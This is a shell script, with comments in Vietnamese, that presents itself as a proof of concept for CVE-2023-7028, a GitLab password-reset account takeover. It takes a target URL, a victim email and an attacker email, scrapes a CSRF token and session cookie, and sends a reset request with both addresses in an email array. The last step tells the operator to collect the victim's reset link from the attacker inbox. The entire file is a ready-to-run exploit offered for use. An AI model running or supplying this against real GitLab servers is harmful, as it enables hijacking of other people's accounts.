#!/bin/sh
# CVE-2023-7028 PoC — GitLab password reset account takeover
# Usage: ./cve-2023-7028.sh <gitlab-url> <victim-email> <attacker-email>

set -u

if [ "$#" -ne 3 ]; then
    echo "Usage: $0 <gitlab-url> <victim-email> <attacker-email>"
    echo "Example: $0 https://gitlab.site.com victim@site.com attacker@evil.com"
    exit 1
fi

URL="${1%/}"      # bỏ trailing slash
VICTIM="$2"
EVIL="$3"

# ── validate ─────────────────────────────────────────────
case "$URL" in
    http://*|https://*) ;;
    *) echo "[!] URL phải bắt đầu bằng http:// hoặc https://"; exit 1 ;;
esac

case "$VICTIM" in
    *@*.*) ;;
    *) echo "[!] Email nạn nhân không hợp lệ: $VICTIM"; exit 1 ;;
esac

case "$EVIL" in
    *@*.*) ;;
    *) echo "[!] Email attacker không hợp lệ: $EVIL"; exit 1 ;;
esac

if [ "$VICTIM" = "$EVIL" ]; then
    echo "[!] Email nạn nhân và attacker phải khác nhau"
    exit 1
fi

# ── step 1: lấy CSRF token + session cookie ──────────────
echo "[*] GET ${URL}/users/sign_in"
body_header=$(curl -k -i -s --max-time 15 "${URL}/users/sign_in")

csrf_token=$(printf '%s\n' "$body_header" \
    | grep -o '<meta name="csrf-token" content="[^"]*' \
    | cut -d'"' -f4 || true)

cookies=$(printf '%s\n' "$body_header" \
    | grep -o '_gitlab_session=[^;]*' \
    | head -n1 || true)

if [ -z "$csrf_token" ]; then
    echo "[!] Không lấy được CSRF token (target có thể đã vá hoặc không phải GitLab)"
    exit 1
fi

if [ -z "$cookies" ]; then
    echo "[!] Không lấy được _gitlab_session cookie"
    exit 1
fi

echo "[*] CSRF token: ${csrf_token:0:20}..."
echo "[*] Cookie: ${cookies:0:40}..."

# ── step 2: gửi reset đến cả 2 email ─────────────────────
echo "[*] POST ${URL}/users/password"
response=$(curl -k -s --max-time 20 -b "$cookies" "${URL}/users/password" \
    -H "Referer: ${URL}/users/password/new" \
    -H "Origin: ${URL}" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    --data "user[email][]=${VICTIM}&user[email][]=${EVIL}" \
    --data-urlencode "authenticity_token=${csrf_token}")

if printf '%s\n' "$response" | grep -q "If your email address exists in our database"; then
    echo "[+] Reset email đã gửi đến:"
    echo "    - nạn nhân:  ${VICTIM}"
    echo "    - attacker:  ${EVIL}"
    echo "[*] Kiểm tra mail ${EVIL}, lấy link reset, rồi đặt password mới thủ công."
else
    echo "[!] Reset request thất bại"
    printf '%s\n' "$response" | head -c 500
    echo
    exit 1
fi